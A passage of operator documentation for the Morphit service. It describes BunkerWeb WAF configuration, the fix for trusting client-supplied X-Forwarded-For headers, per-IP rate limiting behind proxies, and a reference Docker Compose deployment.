    image: bunkerity/bunkerweb:1.6.20   # the version ops/bunkerweb/docker-compose.yml ships
    ports:
      - "80:8080"
      - "443:8443"
    environment:
      API_WHITELIST_IP: "127.0.0.0/8 172.20.0.0/16"   # the scheduler's network
    volumes:
      - /etc/letsencrypt:/etc/letsencrypt:ro
  bunkerweb-scheduler:
    image: bunkerity/bunkerweb-scheduler:1.6.20
    environment:
      BUNKERWEB_INSTANCES: "bunkerweb"  # reaches the instance by name: no Docker socket
      API_WHITELIST_IP: "127.0.0.0/8 172.20.0.0/16"
      SERVER_NAME: "morphit.example.com"
      USE_REVERSE_PROXY: "yes"
      REVERSE_PROXY_HOST: "http://web:3000"
      REVERSE_PROXY_INTERCEPT_ERRORS: "no"   # the app reads the site's own error answers
      AUTO_LETS_ENCRYPT: "no"           # the host's certbot gets the certificate (§35)
      USE_CUSTOM_SSL: "yes"
      CUSTOM_SSL_CERT: "/etc/letsencrypt/live/morphit.example.com/fullchain.pem"
      CUSTOM_SSL_KEY: "/etc/letsencrypt/live/morphit.example.com/privkey.pem"
      HTTP3: "no"                       # only TCP 443 is published
      USE_BAD_BEHAVIOR: "yes"
      BAD_BEHAVIOR_STATUS_CODES: "401 405 444"
      USE_MODSECURITY: "yes"
      USE_BUNKERNET: "no"               # off: each of these tells a third party
      USE_DNSBL: "no"                   # about your visitors, or keeps their
      USE_BLACKLIST: "no"               # addresses (metrics)
      USE_WHITELIST: "no"
      USE_GREYLIST: "no"
      SEND_ANONYMOUS_REPORT: "no"
      USE_METRICS: "no"
      USE_REVERSE_SCAN: "no"
      USE_ANTIBOT: "no"
    volumes:
      - bw-data:/data                   # its database
      - /etc/letsencrypt:/etc/letsencrypt:ro
      # Morphit's job lists (ops/bunkerweb/scheduler/1.6/): nothing fetched from the internet
      - /opt/morphit/ops/bunkerweb/scheduler/1.6/jobs-plugin.json:/usr/share/bunkerweb/core/jobs/plugin.json:ro
      - /opt/morphit/ops/bunkerweb/scheduler/1.6/mmdb-local.py:/usr/share/bunkerweb/core/jobs/jobs/mmdb-local.py:ro
      - /opt/morphit/ops/bunkerweb/scheduler/1.6/pro-plugin.json:/usr/share/bunkerweb/core/pro/plugin.json:ro
volumes:
  bw-data:
```

If the host's certbot gets the certificate through BunkerWeb (§35, "If you used BunkerWeb"), add the Let's Encrypt location from `ops/bunkerweb/bunkerweb.env.example` (`CUSTOM_CONF_SERVER_HTTP_morphit_acme`) to the scheduler's settings.

### Tuning for Morphit specifically

Morphit serves three classes of traffic that need slightly different rules:

1. **Browser GET to /, /orderbook, /post**, etc. — normal web pages. Default ModSecurity + bad-behavior bans work.
2. **JSON API to /relay/v1/*, /v1/*** — rate limits should be MORE generous because a single browser may make 3-10 calls per second during normal use. Recommend `LIMIT_REQ_RATE=30r/s`. Keep antibot off: a JS challenge breaks JSON API calls.
3. **Server-Sent Events at the indexer's `/v1/.../stream` endpoints** (`/v1/orderbook/stream`, `/v1/chat/:a/:b/stream`, `/v1/instances/stream`) — long-lived connections. ModSecurity must NOT inspect the streaming response body (it'll buffer and break the SSE), and rate limiting must be by NEW connection, not by ongoing connection.

Sample BunkerWeb config carving these out (paste in `variables.env`):

```yaml
# Default rules: conservative for browser traffic
LIMIT_REQ_RATE=10r/s
USE_ANTIBOT=no

# Per-URL overrides for the API + SSE
LIMIT_REQ_URL_1=/relay/v1
LIMIT_REQ_RATE_1=30r/s

LIMIT_REQ_URL_2=/v1
LIMIT_REQ_RATE_2=30r/s

# SSE: don't buffer the indexer's streaming responses. BunkerWeb
# matches *_URL_* values as a regex, so this covers every stream
# endpoint (orderbook / chat / chat activity / instances) and the
# sign-in pairing wait.
USE_PROXY_BUFFERING_3=no
PROXY_BUFFERING_URL_3=^/v1/(?:.*/stream|login-pairing/[^/]+/wait)$
```

### www.(your domain)

For a domain of its own (`vigilante.trading`, `example.com.mx` — not a subdomain such as `morphit.timeapp.foundation`), BunkerWeb also answers for `www.<domain>` and sends every request for it, on http and https, to `https://<domain>` with the same path (one `301`). Without it, `www.<domain>` reached the server and got BunkerWeb's "403 Forbidden" page: BunkerWeb serves only the names it is set up for (`SERVER_NAME`; on BunkerWeb 1.5, its own site list — below), and refuses every other (`DISABLE_DEFAULT_SERVER=yes`).

- **DNS.** A `CNAME` record `www` → `<domain>` (or A/AAAA records with the same addresses as the domain's). To check it, on any computer: `getent ahosts www.<domain>` should list the same addresses as `getent ahosts <domain>`.
- **bunkerweb.env.** `SERVER_NAME=<domain> www.<domain>` (the domain first: BunkerWeb takes the first name for its certificate and settings) and `CUSTOM_CONF_SERVER_HTTP_morphit_www_redirect='if ($host = www.<domain>) { return 301 https://<domain>$request_uri; }'` — single-quoted, because Docker Compose replaces `$name` in an env file and `$host` / `$request_uri` would arrive empty. With two names, `CUSTOM_SSL_CERT` / `CUSTOM_SSL_KEY` must name the domain itself, not `${SERVER_NAME}`.
- **Certificate.** The same Let's Encrypt certificate names both. Let's Encrypt checks `www` through the redirect (it follows it to `https://<domain>/.well-known/acme-challenge/…`, which BunkerWeb answers itself, from its own Let's Encrypt folder; §35, "If you used BunkerWeb"), so it renews the same way the domain does, with nothing stopped, and checks every name at each renewal.
- **Installs and upgrades.** The guided install sets it up: it asks Let's Encrypt for the domain, then adds `www` to the same certificate (while `www` does not point at the server yet, only that addition is refused). `sudo morphit-ops upgrade` does it on installed servers once `www` points at the server (looked up from DNS servers directly — systemd-resolved's upstream servers when it runs, not the hosts file): it writes the two settings (a copy of the old file is kept next to it, `bunkerweb.env.bak-<number>`), recreates BunkerWeb's services (a plain `docker restart` keeps a container's old settings), checks the redirect live, proves Let's Encrypt's path with a test file put into BunkerWeb's own Let's Encrypt folder, adds `www` to the certificate — keeping the certificate's own deploy hook, preferred chain and key reuse (not OCSP Must-Staple, which Let's Encrypt no longer issues) — and checks `https://www.<domain>` passes a certificate check. When BunkerWeb refuses the settings, or the site stops answering, the old file goes back. A settings file that names `www` while the running containers do not is loaded by recreating them, once per version of the file; when the Compose service sets `SERVER_NAME` itself (`environment:`) or does not read the file, the file is left alone and the upgrade names what to change. When `www` has no DNS record, it says which record to add; when a certificate names `www` but `www` has no record any more, it is issued again without it (a renewal would fail otherwise). It runs in the upgrade's background part and leaves a step for the next upgrade rather than start one that would not finish in that run's time.

- **BunkerWeb 1.5 with one site.** BunkerWeb serves only the names in its own site list (`bw_services`, in its database) and puts only the first name of `SERVER_NAME` there, so `www.<domain>` was left out however often the containers were recreated. When `nginx -T` inside BunkerWeb shows that `www` is not served although the running containers have it in `SERVER_NAME`, the upgrade adds `www.<domain>` to that list (after a copy of BunkerWeb's database, `db.pre-morphit-sites-<number>.sqlite3`, next to the database inside the scheduler container; the domain stays first), restarts the scheduler so it builds its config again, and checks with `nginx -T` again. It does this only for BunkerWeb's default SQLite database; with another database, or when it cannot add the name, it says so and names the one command whose output to send for a look.

### BunkerWeb 1.6.20 (v1.24.9)

New installs get BunkerWeb 1.6.20 (nginx 1.30.9). It fixes the two HTTP/2 bugs of §24, which 1.5.10 (nginx 1.26.2) has, and six later nginx bugs that 1.6.19 (nginx 1.30.8) still has: CVE-2026-137663, -141128 (a worker crash on TLS 1.3 connections, which Morphit's sites use), -141132, -141133, -141135 and -141138. Its scheduler image also carries SQLite 3.54.1. A server installed earlier runs 1.5.10 (or 1.6.19, where the owner tried the move by hand), and `sudo morphit-ops upgrade` moves it in its background step (`morphit-web-heal`; its outcome is in `/var/log/morphit/web-heal.log` and in the next `morphit-ops status`):

1. It downloads BunkerWeb 1.6.20 first and uses it only when its digest is the one Morphit checked (`IMAGE_DIGESTS` in `lib/bunkerweb16Heal.ts`, read from Docker Hub on a server). If Docker Hub refuses, or serves something else for the tag, nothing changes and the next upgrade tries again.
2. It keeps a full copy in `/var/backups/morphit/bunkerweb-<version>-<time>/` (`<version>` is 1.5.10 or 1.6.19): BunkerWeb's data volume (`bw-data.tar`, with its database), its compose file (`compose.yml`), its settings file (`settings.env`) and where each one was (`stack.json`). BunkerWeb's scheduler is stopped while the copy is made; the site keeps being served.
3. From 1.5.10, it removes the "Pro preview" plugins BunkerWeb 1.5 downloaded without a licence (they do nothing, and 1.6 would try to run them), with BunkerWeb 1.5.10's own code.
4. From 1.5.10, it edits the two files: every BunkerWeb image to 1.6.20; no Docker socket and no docker group for the scheduler (1.6 reaches the instance by name, `BUNKERWEB_INSTANCES=bunkerweb`); Morphit's 1.6 job lists (`ops/bunkerweb/scheduler/1.6/`); no `/data` on the instance (in 1.6 it belongs to the scheduler); `HTTP2=yes`, `HTTP3=no` (only TCP 443 is published), and the Let's Encrypt location below. From 1.6.19 the files already have all that: only the three image tags change.
5. It recreates BunkerWeb and its scheduler (the site is unreachable until the new one has loaded its settings). The scheduler moves its database to 1.6.20 by itself.
6. It checks, by asking this server: BunkerWeb and its scheduler run 1.6.20; nginx is 1.30.7 or later; the site and `www` answer as they did before the move; Let's Encrypt's check file is served for the domain and `www` (following redirects, as Let's Encrypt does); browsers get HTTP/2; BunkerWeb runs with Morphit's privacy settings; the scheduler runs Morphit's job lists and ran none of the jobs that phone home; Morphit's API firewall exception is there once.
7. If anything is off, it puts everything back from the copy, starts the BunkerWeb it had again, checks that the site answers, and says what failed. The new scheduler's log stays next to the copy (`scheduler-1.6.20.log`, addresses masked). The same Morphit release does not try again (each try makes the site unreachable for a moment); the next release does. To try again sooner: `sudo rm /var/lib/morphit-ops/bunkerweb-16-tried && sudo morphit-ops upgrade --heals`.

**The Let's Encrypt location.** Morphit's certbot hook puts Let's Encrypt's check file in BunkerWeb's own folder inside its container (§35). BunkerWeb 1.5 served that folder in every site; 1.6 serves it only for its own ACME client, which Morphit leaves off. So the settings file carries `CUSTOM_CONF_SERVER_HTTP_morphit_acme`, a location that serves `/.well-known/acme-challenge/<token>` from that folder with BunkerWeb's own checks off for it, as 1.5 had them. `morphit-ops upgrade` puts it back if it goes missing.

**Going back.** `sudo morphit-ops bunkerweb restore` puts back the newest copy (data, compose file, settings file), starts the BunkerWeb it holds (1.5.10 or 1.6.19) and checks that the site answers. On 1.5.10 HTTP/2 is off again. From then on the upgrade leaves BunkerWeb on that version; to let it move again: `sudo rm /var/lib/morphit-ops/bunkerweb-hold`.

**When it does not move.** It says why and changes nothing when BunkerWeb is not Morphit's layout: another version than 1.5.10 or 1.6.19, not started by Docker Compose, several compose or settings files, no data volume at `/data`, or a `BUNKERWEB_INSTANCES` naming something else. Then HTTP/2 stays off. To move such a stack by hand, make the same changes as step 4 and keep a copy of `/data` first; BunkerWeb's scheduler moves its own database.

**What changes for you.** Settings now go to the scheduler: `docker logs bunkerweb-scheduler` shows what it did with them (`Successfully reloaded bunkerweb` once a new configuration is loaded). The first start after the move logs once that Morphit's www rule file from 1.5 was "DROPPED" in favour of the same rule from the settings file; that is expected.

### What BunkerWeb does NOT do

- It does NOT prevent name-squatting on Blurt — that's the protocol's account-creation cost (~100 BLURT) plus Morphit's signup-drain stack (§18). Note that **the relay pays this cost**, not the attacker — every signup costs your relay ~100 BLURT regardless of who's behind it. BunkerWeb stops a *web bot* hitting `/v1/account/create` 1000 times a minute, but a determined attacker who's willing to burn through your relay's balance one signup at a time is, by design, allowed to create accounts up to the daily ceiling.
- It does NOT replace the operator-balance alert scanner (§16). A drain attack that's expensive enough to bypass rate limits will still hit that alarm.
- It does NOT replace `db-password-placeholder-smoke` (§30) or the rest of the static smoke suite.

### Where to monitor

```sh
journalctl -u bunkerweb.service -f
# Or via the web UI at https://your-host:7000 (if you enabled it)
```

Leave `USE_REAL_IP=no` (the shipped value). BunkerWeb is the public edge, so the socket address it sees already IS the visitor; `USE_REAL_IP=yes` makes it believe the visitor's own `X-Forwarded-For` instead. Only turn it on if you put a CDN or load balancer in front of BunkerWeb, and then list only that proxy's ranges in `REAL_IP_FROM` — never `0.0.0.0/0`. See "Relay client IP (v1.18.0)" below.

### CRITICAL: trusted-proxy IPs for BunkerWeb deployments

Since v1.20.0 the relay (like the indexer) trusts forwarded headers by default from loopback **plus `172.16.0.0/12`** — Docker's default bridge pool, which covers the shipped compose (`172.20.0.0/16`) and the other bridges Docker hands out (`172.17`–`172.31`). So a Docker-compose BunkerWeb needs **no** `MORPHIT_RELAY_TRUSTED_PROXY_IPS`. Before v1.20.0 the default was loopback only, and a relay on a bridge not listed in its env saw the frontend container as the client of every request: the per-IP signup limits (2 a day, the spacing) applied to the whole site.

| Topology | Relay sees socket peer as | Setting needed |
|---|---|---|
| BunkerWeb in Docker compose alongside the relay (shipped) | Docker bridge IP in `172.16.0.0/12` | None (default) |
| Docker with a `10.x` address pool, a LAN proxy, a proxy on another host, a CDN | That proxy's address | `MORPHIT_RELAY_TRUSTED_PROXY_IPS=<its CIDR>` |
| nginx on the same host (bare metal) | Loopback | None — loopback is always trusted |

`MORPHIT_RELAY_TRUSTED_PROXY_IPS` (in `/etc/morphit/relay.env`), when set, REPLACES the default (loopback stays trusted). At boot the relay logs `trusted_proxies_configured` with `source: default` or `source: MORPHIT_RELAY_TRUSTED_PROXY_IPS` and the CIDRs in force. In the canonical topology the relay's immediate socket peer is the `frontend` container (requests flow BunkerWeb → frontend → relay). BunkerWeb (with `USE_REAL_IP=no`) passes the visitor it saw on its socket as `X-Real-IP`; the `frontend` forwards exactly that one address as `X-Forwarded-For`, and the relay takes the right-most address in the chain that is not a trusted proxy. See "Relay client IP (v1.18.0)" below.

#### Relay client IP (v1.18.0)

**What was wrong.** The relay took the LEFTMOST `X-Forwarded-For` entry. nginx's `$proxy_add_x_forwarded_for` means "whatever the visitor sent, then `$remote_addr`", so the leftmost entry is whatever the visitor typed: `X-Forwarded-For: 10.N.0.1` got a fresh rate-limit bucket per request and walked past every per-IP signup defense (hourly and daily limits, spacing, invite binding, the sequential-name detector, the ALTCHA trigger). On BunkerWeb boxes it was worse: BunkerWeb shipped `USE_REAL_IP=yes` with `REAL_IP_FROM=0.0.0.0/0`, so the public edge believed that header from the whole internet, and its own bans and rate limits could be dodged the same way.

**How the relay reads the client now** (`apps/relay/src/middleware/ip.ts`):

1. From a loopback peer (nginx on the same host), `X-Real-IP` wins. The shipped nginx configs set it to `$remote_addr`, which the visitor cannot choose. This is what the indexer already did.
2. Otherwise it walks `X-Forwarded-For` from the RIGHT, skipping addresses in the trusted set (loopback plus `MORPHIT_RELAY_TRUSTED_PROXY_IPS`), and takes the first address it does not trust.
3. If every entry is a trusted address (a visitor who reached the proxy from a local address, such as Tor through the frontend container), it uses the right-most entry, which your own proxy wrote.
4. If nothing is usable, it uses the socket peer. `X-Real-IP` from a non-loopback proxy is ignored, because the BunkerWeb frontend does not set it.

**What the shipped configs do now.** `ops/nginx/web.conf` and `ops/nginx/relay.conf` send `X-Forwarded-For $remote_addr` to the relay (overwrite, never append). `ops/bunkerweb/frontend/nginx.conf` sends the address BunkerWeb wrote (its `X-Real-IP`) as the only `X-Forwarded-For` entry for requests on its edge listener `:8088` from `172.16.0.0/12`, and `$remote_addr` for everything else, including Tor/I2P through the published `127.0.0.1` port (the Docker bridge gateway) and other containers on the bridge. It also clears `X-Real-IP`. If BunkerWeb still targets `:80`, everyone shares one bucket (fail-safe); nobody gets to pick their address. BunkerWeb ships `USE_REAL_IP=no`.

**Until the box runs this release's frontend config** (the old `$proxy_add_x_forwarded_for` form), a Tor visitor could type an `X-Forwarded-For` entry that the relay and indexer now reach, because the gateway hop is trusted. `morphit-ops upgrade` refreshes the frontend config and verifies the served `/v1/` and `/relay/` blocks carry the new form — upgrade rather than leaving an old frontend running.

**Tor and I2P.** Everyone arriving over Tor or I2P still shares one bucket (`127.0.0.1` on bare metal, the bridge gateway behind BunkerWeb), exactly as before. The difference is that they can no longer type their way out of it.

**Existing nodes.** `morphit-ops upgrade` refreshes the frontend `nginx.conf` as before. Its BunkerWeb WAF heal now also sets `USE_REAL_IP=no` in `/etc/bunkerweb/bunkerweb.env` when it trusts `X-Forwarded-For` from a `/0` range or from BunkerWeb's default private ranges (`REAL_IP_FROM` unset). A `REAL_IP_FROM` that lists specific ranges, as for a deliberate CDN, is left alone. The heal then checks the running container (`nginx -T` inside BunkerWeb). `docker restart` keeps a container's old environment, so if `set_real_ip_from` is still loaded, the heal recreates the containers from compose (`docker compose up -d --force-recreate`), waits and checks again. If that still doesn't take, it prints the one command to run. Bare-metal `ops/nginx/web.conf` is not re-rendered by the upgrade. It doesn't need to be for this fix: the shipped `/relay/` block has always set `X-Real-IP $remote_addr`, and the relay now prefers that from a loopback peer. That covers clearnet and Tor visitors alike. You can still copy the new `/relay/` block (`X-Forwarded-For $remote_addr`) into your vhost and run `nginx -s reload` to keep it in step with the repo.

**If you deploy your OWN compose** on a network outside `172.16.0.0/12` (Docker's usual pools — `172.17.0.0/16` for the default `bridge`, `172.18–31.x` for user-defined networks — are all inside it and need nothing), find YOUR bridge network's CIDR:

```sh
docker network inspect <your-compose-network> --format '{{range .IPAM.Config}}{{.Subnet}}{{end}}'
# Example output: 172.18.0.0/16
```

Then set it in the relay's environment:

```ini
# /etc/morphit/relay.env (a systemd Environment= line would lose to this file)
MORPHIT_RELAY_TRUSTED_PROXY_IPS=10.10.0.0/16
```

For multi-host BunkerWeb (BunkerWeb on a separate machine):

```ini
# Pass the BunkerWeb host's actual IP, NOT a CIDR (the host
# is one fixed address, not a range)
MORPHIT_RELAY_TRUSTED_PROXY_IPS=10.0.0.5
```

For multiple proxies (e.g., BunkerWeb in Docker + a CDN in front of it):

```ini
# Comma-separated.  Each entry is either a bare IP or a CIDR.
MORPHIT_RELAY_TRUSTED_PROXY_IPS=172.18.0.0/16,10.0.0.5
```

**SECURITY WARNING.** This is the most dangerous knob in the relay's configuration. Setting it too broad — e.g., `0.0.0.0/0`, or a CIDR that covers more than your actual proxy — lets ANY remote client forge `X-Forwarded-For` to bypass per-IP rate limits and drain the relay's BLURT. Always pass the NARROWEST CIDR that covers your actual proxy. The relay logs `trusted_proxies_configured` at boot with the parsed exact-count and CIDR-count; verify it matches your expectation. Malformed entries (like a typo `172.18.0.0/3X`) are logged as `trusted_proxies_some_rejected` — an operator who sees that line in their boot log should fix their config immediately.

To verify the trust chain is working end-to-end after configuring, use behaviour, not logs (the relay logs no client addresses or bucket keys): from one client (your laptop), hit a rate-limited endpoint until it answers `429`, then immediately make the same request from a second client on a different network (your phone on mobile data). If the phone is also refused, every visitor is sharing one bucket — the proxy's address — and the trust chain is broken. If the phone gets through, each visitor has their own bucket.

**The indexer too (v1.20.0).** Until v1.20.0 the indexer believed forwarded headers only from loopback, so on every BunkerWeb box the frontend container (172.20.0.x) was the "client" of every request: ONE rate-limit bucket for the whole instance (120 list reads a minute shared by all visitors). The indexer now trusts `127.0.0.0/8`, `::1` and `172.16.0.0/12` (Docker's default bridge pool) by default — no env change needed on the shipped compose — and reads the client from `X-Forwarded-For`, rightmost address first, skipping trusted hops. Set `MORPHIT_INDEXER_TRUSTED_PROXY_CIDRS` (comma-separated CIDRs; it REPLACES the default, loopback stays trusted) only if your frontend container is outside `172.16.0.0/12`. Tor/I2P visitors still share one bucket (the bridge gateway), as before.

### Compatibility with §37 server hardening

BunkerWeb interacts with several of §37's hardening directives. Check these before deploying both:

**§37.1 SSH hardening** — No conflict. BunkerWeb listens on 80/443; SSH is on 22. The two never touch the same port.

**§37.4 Mount hardening (`noexec` on /tmp).** If you run BunkerWeb in Docker, `noexec` on `/tmp` is fine because Docker's overlay filesystem isolates the container's `/tmp` from the host's. If you run BunkerWeb directly via `apt` package, BunkerWeb's nginx config-test step (`bw-cli` and ModSecurity rule compilation) may require executing scripts in `/tmp`. If `bw-cli` errors out citing permission-denied on /tmp scripts, temporarily remount /tmp executable for the upgrade window (see §37.4 for the procedure).

**§37.5 Systemd hardening.** BunkerWeb's official systemd unit ships with reasonable isolation defaults. If you've applied a custom `hardening.conf` drop-in to ALL services, audit BunkerWeb's drop-in too — `ProtectSystem=strict` is fine but `RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6` MUST allow `AF_NETLINK` if BunkerWeb's traffic-shaping plugin is loaded (it queries iptables via netlink).

**§37.13 Outbound egress allowlist.** As Morphit configures it, BunkerWeb makes no outbound connection of its own: the certificate comes from the host's certbot (Let's Encrypt), the GeoIP files come from the BunkerWeb image, and its update check, Pro-plugin download, DNSBL, BunkerNet and reverse-DNS lists are off (§37.13a). An egress allowlist therefore needs nothing for BunkerWeb itself.

**§34 fail2ban.** Most fail2ban rules watch `/var/log/auth.log` (SSH) — no conflict. If you've added a Morphit-specific fail2ban rule that watches the relay's HTTP error log for `429`s, double-check the log format: BunkerWeb's nginx writes a different format than stock nginx. Since v1.20.0 the shipped BunkerWeb keeps no visitor addresses at all (its `LOG_FORMAT` names none and its container has no Docker log), so there is no address log for fail2ban to watch — rely on BunkerWeb's own bad-behavior bans, which work in memory.

**§37.8 Postgres hardening.** No interaction. BunkerWeb doesn't touch the Postgres port.

### Advanced WAF rule tuning for Morphit

BunkerWeb's default ModSecurity ruleset (CRS 4.x) catches OWASP Top-10 attacks. Morphit's signup endpoints have a few characteristics that benefit from tuning beyond the defaults:

**1. Whitelist the signup endpoint's request body.** Morphit's `/v1/account/create` body contains four base58-encoded BLT-prefixed public keys. CRS rule 920420 ("Request content type is not allowed") might false-positive on `application/json` bodies that look unusual to it. Add to BunkerWeb's variables.env:

```yaml
# Whitelist Morphit's signup endpoints from CRS rules that
# false-positive on legitimate signed-op payloads.
MODSECURITY_CRS_BLACKLIST_RULES=920420 921120 942100
# 920420 — content type whitelist (JSON acct-create body)
# 921120 — HTTP request smuggling (paranoid mode)
# 942100 — SQL injection regex (matches BLT-prefixed keys)
```

You can add per-URI whitelists rather than disabling rules globally:

```yaml
# Disable rules ONLY for /v1/account/create
MODSECURITY_CRS_REMOVE_RULES_BY_URI=^/v1/account/create$ 920420 921120 942100
```

**2. Tighten the rate limits for `/v1/account/invite` specifically.** The invite endpoint is where the real-money cost lives. BunkerWeb's per-URI rate limit can be MUCH tighter here than the default:

```yaml
# Default: 30/s for the JSON API surface
LIMIT_REQ_RATE=30r/s

# Per-URI override: invite endpoint specifically.  3/s is plenty
# for any real user (they call it once per signup).
LIMIT_REQ_URL_3=/v1/account/invite
LIMIT_REQ_RATE_3=3r/s
LIMIT_REQ_BURST_3=10
```

**3. Block known malicious IP ranges in the host firewall, not the BunkerWeb blacklist.** BunkerWeb's blacklist plugin also runs a reverse-DNS query for every visitor and turns Tor users away, so Morphit leaves it off (`USE_BLACKLIST=no`). If you've identified attacker ranges during an incident, block them with UFW instead (documentation ranges shown):

```sh
sudo ufw insert 1 deny from 203.0.113.0/24
sudo ufw insert 1 deny from 198.51.100.50
```

**4. No country blocks.** No Morphit instance turns visitors away by country. Federation exists so that people whose country blocks or firewalls services (China, Iran, North Korea, …) can still reach the instance of their choice. `BLACKLIST_COUNTRY` and `WHITELIST_COUNTRY` stay empty. `morphit-ops upgrade` empties a country list in BunkerWeb's settings file (also per-site `<name>_BLACKLIST_COUNTRY` lines), removes one saved in BunkerWeb's web UI from BunkerWeb's database (keeping a copy of the database first), and checks BunkerWeb runs without one; a list set any other way (an Autoconf label, a compose `environment:` entry) is named in its output and in `sudo morphit-ops status`, with where to clear it. Block attacking addresses or networks instead (item 3).

**5. No per-AS (ASN) blocks.** BunkerWeb's ASN blocks need the blacklist plugin, with its per-visitor reverse-DNS queries, and they turn away everyone on a VPN or hosting network — often the privacy-minded users Morphit is for. Morphit ships none.

**6. Keep BunkerWeb's antibot off.** In BunkerWeb 1.5 `USE_ANTIBOT` is site-wide: it challenges every visitor to the whole site, and `ANTIBOT_URI` only sets where the challenge page renders (1.6 adds `ANTIBOT_INCLUDE_URI` / `ANTIBOT_IGNORE_URI`; Morphit still keeps it off). On a live API path it breaks the signup flow. Morphit's own ALTCHA proof-of-work already guards signup (§18).

**7. Bigger request-body limit ONLY for canary verification.** The canary endpoint at `/canary.txt` returns a few KB; defaults are fine. But if you ever serve large operator-disclosure documents (e.g., `/operator-disclosure.pdf`), bump `MAX_CLIENT_SIZE` to allow them:

```yaml
MAX_CLIENT_SIZE=10m
# For specific URIs:
MAX_CLIENT_SIZE_URL_1=/disclosures
MAX_CLIENT_SIZE_RATE_1=20m
```

### When to NOT add BunkerWeb

BunkerWeb is excellent for medium-traffic instances. It's overkill for:

- **A small private instance** (under ~50 daily signups). Caddy's built-in TLS + Morphit's own rate limits are sufficient.
- **Tor-only / I2P-only deployments.** Those run behind their respective network-layer protections; an additional WAF in front is mostly redundant and adds attack surface.
- **Resource-constrained VPS** (under 1GB RAM). BunkerWeb's nginx + ModSecurity + lua plugins use ~200-400MB resident; on a 1GB host that's a meaningful fraction of your headroom.

For those cases, a plain nginx or Caddy front (§14) is enough; tune Morphit's own §18 layers.

---

## 33. Docker deployment — optional alternative to bare-metal

The default install in `RUN-A-MORPHIT-NODE.md` is bare-metal: clone the repo, install Node.js, run `npm install`, run `systemctl enable` on the unit files. **That's the recommended path** for first-time operators because there's no extra abstraction layer to debug when something's wrong. This section is for operators who already use Docker for everything else and want consistency with their existing fleet.

### What Docker buys you

- **Consistent environment** — Node version, libsodium, Postgres client all pinned in the image.
- **Easier rollback** — `docker compose down && docker compose up -d --pull=always` swaps the running version without touching the host.
- **Isolation** — the indexer/relay run in containers; a compromise of those processes doesn't touch the host filesystem (with proper volume scoping).

### What Docker costs you

- **Slightly more complex backups** — the DB volume needs to be in your backup path, not just `/var/lib/postgresql`.
- **One more thing to keep updated** — the base image, in addition to the host OS and the Morphit code.
- **Networking hops** — adds 1-3 ms per request unless you use `network_mode: host`.

### Compose example

There's no `docker-compose.yml` shipped in the repo (deliberately — Docker is one of several deployment options, not the canonical one). Below is a tested-shape reference. Drop into the repo root or a sibling dir.

> **Caveat.** The two classes of secret reference in the example
> below behave differently — read carefully before copying:
>
> - **DB password from a file is NOT yet implemented.**
>   `MORPHIT_INDEXER_DB_PASSWORD_FILE` and `MORPHIT_RELAY_DB_PASSWORD_FILE` are
>   ignored today; the services read the password directly from
>   `MORPHIT_INDEXER_DATABASE_URL` / `MORPHIT_RELAY_DATABASE_URL`. Until the
>   `*_FILE` pattern lands, **inline credentials in the DATABASE_URL** for the
>   Compose example to work — e.g.
>   `postgres://morphit_indexer:<password>@postgres:5432/morphit_indexer`.
>   Implementation tracked in the backlog.
> - **The relay key + passphrase from a file ARE implemented** and work exactly
>   as shown. `MORPHIT_RELAY_ACTIVE_KEY_FILE` is **required** and reads the
>   encrypted keystore from the mounted secret path; `MORPHIT_RELAY_ACTIVE_KEY_PASSPHRASE_FILE`
>   reads the unlock passphrase from its mounted secret. (Earlier revisions of
>   this example named these `MORPHIT_RELAY_KEYSTORE_PATH` /
>   `MORPHIT_RELAY_PASSPHRASE_FILE`, which the relay never reads — copying that
>   would set ignored vars, omit the required `…ACTIVE_KEY_FILE`, and the relay
>   would fail to boot.)

```yaml
# docker-compose.yml
services:
  postgres:
    image: postgres:17-alpine
    restart: unless-stopped
    environment:
      POSTGRES_USER: morphit_indexer
      POSTGRES_PASSWORD_FILE: /run/secrets/db_password
      POSTGRES_DB: morphit_indexer
    secrets:
      - db_password
    volumes:
      - pgdata:/var/lib/postgresql/data
      # Backup mount: the morphit-backup.sh script (§31) runs
      # ON THE HOST, but pg_dump connects via TCP to the
      # container.  Make sure the container's port 5432 is
      # bound to 127.0.0.1 only.
    ports:
      - "127.0.0.1:5432:5432"
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U morphit_indexer"]
      interval: 10s
      timeout: 5s
      retries: 5

  indexer:
    build:
      context: .
      dockerfile: apps/indexer/Dockerfile
    restart: unless-stopped
    environment:
      MORPHIT_INDEXER_DATABASE_URL: "postgres://morphit_indexer@postgres:5432/morphit_indexer"
      MORPHIT_INDEXER_DB_PASSWORD_FILE: /run/secrets/db_password
    secrets:
      - db_password
    depends_on:
      postgres:
        condition: service_healthy
    ports:
      # Indexer's loopback HTTP port — must match the
      # MORPHIT_INDEXER_LISTEN_PORT default of 8081.  nginx /
      # Caddy / BunkerWeb upstream points at 127.0.0.1:8081.
      - "127.0.0.1:8081:8081"

  relay:
    build:
      context: .
      dockerfile: apps/relay/Dockerfile
    restart: unless-stopped
    environment:
      MORPHIT_RELAY_DATABASE_URL: "postgres://morphit_indexer@postgres:5432/morphit_indexer"
      MORPHIT_RELAY_DB_PASSWORD_FILE: /run/secrets/db_password
      MORPHIT_RELAY_ACTIVE_KEY_FILE: /run/secrets/relay_keystore
      MORPHIT_RELAY_ACTIVE_KEY_PASSPHRASE_FILE: /run/secrets/relay_passphrase
    secrets:
      - db_password
      - relay_keystore
      - relay_passphrase
    depends_on:
      postgres:
        condition: service_healthy
    ports:
      # Relay's loopback HTTP port — must match the
      # MORPHIT_RELAY_LISTEN_PORT default of 8080.
      - "127.0.0.1:8080:8080"

  web:
    build:
      context: .
      dockerfile: apps/web/Dockerfile
    restart: unless-stopped
    ports:
      - "127.0.0.1:3000:3000"

secrets:
  db_password:
    file: ./secrets/db_password
  relay_keystore:
    file: ./apps/relay/keystore.json
  relay_passphrase:
    file: ./secrets/relay_passphrase

volumes:
  pgdata:
```

### Dockerfiles

The repo doesn't ship Dockerfiles (intentional — they're lightweight enough that operators who want them write them once for their fleet). A starter shape for `apps/relay/Dockerfile`:

```dockerfile
FROM node:22-alpine
RUN apk add --no-cache postgresql-client
WORKDIR /app
COPY package.json package-lock.json ./
COPY apps/relay/package.json apps/relay/
COPY packages/*/package.json packages/*/
RUN npm ci --omit=dev
COPY . .
USER node
CMD ["npm", "start", "-w", "apps/relay"]
```

Same shape for `apps/indexer` and `apps/web` (the web one's CMD is `npm run start -w apps/web` after a build step).

### Backups in Docker

The `morphit-backup.sh` script from §31 still runs on the HOST, not inside a container. Update `backup.env`:

```sh
DB_NAME=morphit_indexer
DB_USER=morphit_indexer
